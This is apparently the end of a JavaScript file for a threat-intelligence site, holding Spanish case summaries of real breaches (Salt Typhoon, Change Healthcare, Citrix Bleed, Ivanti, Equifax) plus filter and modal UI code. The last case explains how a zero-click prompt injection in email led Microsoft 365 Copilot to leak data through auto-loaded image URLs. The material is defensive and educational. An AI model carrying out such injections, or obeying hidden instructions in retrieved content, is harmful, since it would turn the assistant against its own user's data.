            <strong>CONTEXTO:</strong> Descubierto en 2024 tras las brechas en grandes operadores estadounidenses, Salt Typhoon es un grupo de espionaje respaldado por China. Un aviso conjunto de 13 países de agosto de 2025 describió su actividad, al menos desde 2021, en 80 países y contra más de 200 empresas estadounidenses.<br><br>
            <strong>ANÁLISIS TÉCNICO:</strong>
            <ul>
                <li><strong>Acceso Inicial:</strong> Vulnerabilidades conocidas y sin parchear en dispositivos perimetrales, no de día cero: Cisco IOS XE (CVE-2023-20198, CVE-2023-20273), Cisco Smart Install (CVE-2018-0171), Ivanti (CVE-2024-21887) y Palo Alto Networks (CVE-2024-3400).</li>
                <li><strong>Persistencia:</strong> Acceso de larga duración a routers de backbone, provider-edge y customer-edge, con cambios de configuración que sobreviven a la operación habitual.</li>
                <li><strong>Objetivo:</strong> Recopilación de registros de llamadas y comunicaciones, incluido el acceso a los sistemas de interceptación legal (CALEA) usados para la vigilancia autorizada judicialmente.</li>
            </ul><br>
            <strong>IMPACTO Y EFECTOS:</strong> Una de las mayores campañas de espionaje en telecomunicaciones jamás reveladas, extendida a redes gubernamentales, de transporte, hoteleras y militares.<br><br>
            <strong>RESOLUCIÓN:</strong> El aviso internacional conjunto señaló a tres empresas chinas vinculadas a las operaciones. Lecciones: controles de integridad de la configuración de los routers, parcheo rápido de los dispositivos perimetrales y cifrado de extremo a extremo para las comunicaciones sensibles.
        `,
        "case-23": `
            <strong>CONTEXTO:</strong> En febrero de 2024 los afiliados de ALPHV/BlackCat atacaron a Change Healthcare (UnitedHealth Group), que procesa buena parte de las reclamaciones de seguros médicos de EE. UU.<br><br>
            <strong>ANÁLISIS TÉCNICO:</strong>
            <ul>
                <li><strong>Acceso Inicial:</strong> El 12 de febrero se usaron credenciales comprometidas en un portal de acceso remoto de Citrix que no tenía autenticación multifactor.</li>
                <li><strong>Tiempo de Permanencia:</strong> Nueve días de movimiento lateral y exfiltración de datos antes del despliegue del ransomware, el 21 de febrero.</li>
                <li><strong>Extorsión:</strong> UnitedHealth pagó un rescate de 22 millones de dólares en Bitcoin; según su CEO, la empresa no recuperó los datos.</li>
            </ul><br>
            <strong>IMPACTO Y EFECTOS:</strong> Semanas de interrupciones para farmacias, hospitales y la tramitación de reclamaciones. 192,7 millones de personas afectadas: la mayor brecha sanitaria jamás registrada en EE. UU.<br><br>
            <strong>RESOLUCIÓN:</strong> Hubo audiencias en el Congreso y UnitedHealth activó la MFA en todos sus sistemas externos. Lecciones: MFA en toda superficie de acceso remoto y gestión del riesgo de proveedores críticos.
        `,
        "case-24": `
            <strong>CONTEXTO:</strong> Vulnerabilidad crítica (CVSS 9.4) en Citrix NetScaler ADC y NetScaler Gateway, corregida el 10 de octubre de 2023 pero explotada como día cero desde finales de agosto de 2023.<br><br>
            <strong>ANÁLISIS TÉCNICO:</strong>
            <ul>
                <li><strong>Vulnerabilidad:</strong> Lectura fuera de los límites del búfer, sin autenticación, que expone memoria del appliance con tokens de sesión válidos.</li>
                <li><strong>Explotación:</strong> El atacante reutiliza el token robado para apoderarse de una sesión ya autenticada: sin contraseña y sin solicitud de MFA.</li>
                <li><strong>Post-Explotación:</strong> Los afiliados de LockBit 3.0 usaron el acceso para ejecutar scripts, moverse lateralmente y desplegar ransomware.</li>
            </ul><br>
            <strong>IMPACTO Y EFECTOS:</strong> Entre las víctimas, Boeing Distribution y la filial estadounidense de ICBC, el mayor banco del mundo. Miles de appliances seguían sin parchear semanas después de la corrección.<br><br>
            <strong>RESOLUCIÓN:</strong> Aplicar el parche y después cerrar todas las sesiones activas y persistentes: la actualización por sí sola no invalida los tokens ya robados. Un aviso conjunto CISA/FBI #StopRansomware compartió los IOC aportados por Boeing.
        `,
        "case-25": `
            <strong>CONTEXTO:</strong> En enero de 2024 Volexity informó de un actor vinculado a China que encadenaba dos días cero en las pasarelas VPN Ivanti Connect Secure y Policy Secure. En pocos días siguió la explotación masiva por parte de varios actores.<br><br>
            <strong>ANÁLISIS TÉCNICO:</strong>
            <ul>
                <li><strong>Vulnerabilidades:</strong> CVE-2023-46805 (omisión de autenticación, CVSS 8.2) y CVE-2024-21887 (inyección de comandos, CVSS 9.1), a las que se sumó después CVE-2024-21893 (SSRF).</li>
                <li><strong>Explotación:</strong> Encadenadas, permiten ejecutar comandos en el appliance sin autenticación, algo usado para instalar webshells y robar credenciales.</li>
                <li><strong>Alcance:</strong> El 22 de enero de 2024 Censys contaba más de 26.000 pasarelas expuestas, 412 de ellas ya con una puerta trasera.</li>
            </ul><br>
            <strong>IMPACTO Y EFECTOS:</strong> Compromiso justo del dispositivo que debería proteger el acceso remoto. CISA advirtió de que los atacantes podían mantener persistencia a nivel root incluso tras un restablecimiento de fábrica.<br><br>
            <strong>RESOLUCIÓN:</strong> La directiva de emergencia 24-01 de CISA obligó a las agencias federales a mitigar y después desconectar y reconstruir los appliances afectados. Lecciones: tratar los appliances perimetrales como objetivos de alto valor, con comprobaciones de integridad externas y parcheo rápido.
        `,
        "case-26": `
            <strong>CONTEXTO:</strong> En 2017 los atacantes vulneraron Equifax, una de las tres agencias de crédito de EE. UU., a través de un portal público de reclamaciones basado en Apache Struts.<br><br>
            <strong>ANÁLISIS TÉCNICO:</strong>
            <ul>
                <li><strong>Vulnerabilidad:</strong> CVE-2017-5638, una inyección OGNL en Apache Struts publicada y corregida el 7 de marzo de 2017; el DHS avisó a Equifax al día siguiente.</li>
                <li><strong>Fallo:</strong> El parche nunca se aplicó al portal de reclamaciones ACIS, que los atacantes empezaron a explotar a mediados de mayo de 2017.</li>
                <li><strong>Punto Ciego de Detección:</strong> Un certificado caducado en un dispositivo de inspección de tráfico ocultó la exfiltración cifrada durante 76 días, hasta su renovación a finales de julio.</li>
            </ul><br>
            <strong>IMPACTO Y EFECTOS:</strong> Quedaron expuestos los datos personales de unos 148 millones de estadounidenses, además de residentes en Reino Unido y Canadá.<br><br>
            <strong>RESOLUCIÓN:</strong> Un acuerdo con la FTC, la CFPB y los estados de EE. UU. de hasta 700 millones de dólares; en 2020 EE. UU. acusó a cuatro miembros del ejército chino. Lecciones: SLA de parcheo que se cumplan, inventario completo de activos y una monitorización que no pueda fallar en silencio.
        `,
        "case-27": `
            <strong>CONTEXTO:</strong> Descubierta por Aim Labs en enero de 2025 y publicada en junio de 2025: una vulnerabilidad crítica (CVSS 9.3) en Microsoft 365 Copilot que permitía a un atacante externo exfiltrar datos con un solo correo, sin ningún clic de la víctima.<br><br>
            <strong>ANÁLISIS TÉCNICO:</strong>
            <ul>
                <li><strong>Inyección:</strong> Instrucciones ocultas en un correo de aspecto normal, redactadas como si se dirigieran al lector humano para eludir los clasificadores contra la inyección de prompts (XPIA) de Microsoft.</li>
                <li><strong>Activación:</strong> Cuando el usuario pregunta después a Copilot algo relacionado, la recuperación lleva el correo al contexto junto a datos internos privilegiados: una 'LLM scope violation'.</li>
                <li><strong>Exfiltración:</strong> Se induce al modelo a insertar datos sensibles en un enlace o en la URL de una imagen que el cliente carga automáticamente, entregándolos al atacante.</li>
            </ul><br>
            <strong>IMPACTO Y EFECTOS:</strong> No se informó de explotación real, pero demostró que cualquier agente que lea contenido no fiable (correos, páginas web, documentos) puede volverse contra su propio usuario.<br><br>
            <strong>RESOLUCIÓN:</strong> Microsoft corrigió el fallo en el servidor en mayo de 2025, sin que los clientes tuvieran que hacer nada. Lecciones del OWASP Top 10 para aplicaciones LLM: tratar como no fiable el contenido recuperado, separar los niveles de confianza y filtrar la salida del modelo antes de mostrarla.
        `
    }
};

document.addEventListener('DOMContentLoaded', () => {
    // 1. GESTIONE FILTRI
    const filterButtons = document.querySelectorAll('.filter-btn');
    const cards = document.querySelectorAll('.intel-card');

    filterButtons.forEach(btn => {
        btn.addEventListener('click', () => {
            filterButtons.forEach(b => b.classList.remove('active'));
            btn.classList.add('active');

            const filterValue = btn.getAttribute('data-key');

            cards.forEach(card => {
                const category = card.getAttribute('data-category');
                if (filterValue === 'filter_all' || 
                   (filterValue === 'filter_apt' && category === 'apt_groups') || 
                   (filterValue === 'filter_vuln' && category === 'vulnerabilities')) {
                    card.style.display = 'flex';
                } else {
                    card.style.display = 'none';
                }
            });
        });
    });

    // 2. GESTIONE LINGUA
    const langButtons = document.querySelectorAll('.lang-btn');
    langButtons.forEach(button => {
        button.addEventListener('click', () => {
            const lang = button.getAttribute('data-lang');
            langButtons.forEach(btn => btn.classList.remove('active'));
            button.classList.add('active');

            // Traduci elementi UI
            document.querySelectorAll('[data-key]').forEach(element => {
                const key = element.getAttribute('data-key');
                if (translations[lang][key]) {
                    element.textContent = translations[lang][key];
                }
            });
            
            // Aggiorna anche il contenuto del modal se è aperto
            const modal = document.getElementById('report-modal');
            if (modal.classList.contains('active')) {
                const currentCardId = modal.getAttribute('data-current-card');
                document.getElementById('modal-content').innerHTML = reportDetails[lang][currentCardId];
            }
        });
    });

    // 3. GESTIONE MODAL (REPORT COMPLETI)
    const modal = document.getElementById('report-modal');
    const closeBtn = document.querySelector('.modal-close');
    const overlay = document.querySelector('.modal-overlay');
    const reportsArchive = document.querySelector('.reports-archive'); // Seleziona il contenitore corretto

    document.querySelectorAll('.view-report-btn').forEach(button => {
        button.addEventListener('click', (e) => {
            e.preventDefault(); // Previene il comportamento del link se presente
            const card = e.target.closest('.intel-card');
            const caseId = card.querySelector('.case-id').textContent;
            const caseTitle = card.querySelector('h3').textContent;
            const cardId = card.id;
            const currentLang = document.querySelector('.lang-btn.active').getAttribute('data-lang');

            // Popola Modal
            document.getElementById('modal-case-id').textContent = caseId;
            document.getElementById('modal-title').textContent = caseTitle;
            document.getElementById('modal-content').innerHTML = reportDetails[currentLang][cardId] || "Content under decryption...";
            
            // Salva l'ID della card attiva nel modal (serve per la traduzione in tempo reale)
            modal.setAttribute('data-current-card', cardId);

            // Mostra Modal
            modal.classList.add('active');
            // Blocca lo scroll solo sulla griglia, non sul body
            if (reportsArchive) reportsArchive.style.overflowY = 'hidden'; 
        });
    });

    // Chiusura Modal Report
    const closeModal = () => {
        modal.classList.remove('active');
        // Ripristina lo scroll sulla griglia
        if (reportsArchive) reportsArchive.style.overflowY = 'auto';
    };

    closeBtn.addEventListener('click', closeModal);
    overlay.addEventListener('click', closeModal);

    // 4. GESTIONE CARICAMENTO (OVERLAY)
    const loadingOverlay = document.getElementById('loading-overlay');
    if(loadingOverlay) {
        setTimeout(() => {
            loadingOverlay.classList.add('hidden');
        }, 1800);
    }
    
    // 5. GESTIONE MODALE CVE DATABASE (NUOVO)
    const cveBtn = document.getElementById('open-cve-db');
    const cveModal = document.getElementById('cve-modal');
    
    if (cveBtn && cveModal) {
        const cveCloseBtn = cveModal.querySelector('.cve-close');
        const cveOverlay = cveModal.querySelector('.modal-overlay');

        cveBtn.addEventListener('click', () => {
            cveModal.classList.add('active');
            if (reportsArchive) reportsArchive.style.overflowY = 'hidden'; // Blocca scroll griglia
        });

        const closeCveModal = () => {
            cveModal.classList.remove('active');
            if (reportsArchive) reportsArchive.style.overflowY = 'auto'; // Ripristina scroll griglia
        };

        if (cveCloseBtn) cveCloseBtn.addEventListener('click', closeCveModal);
        if (cveOverlay) cveOverlay.addEventListener('click', closeCveModal);
    }
});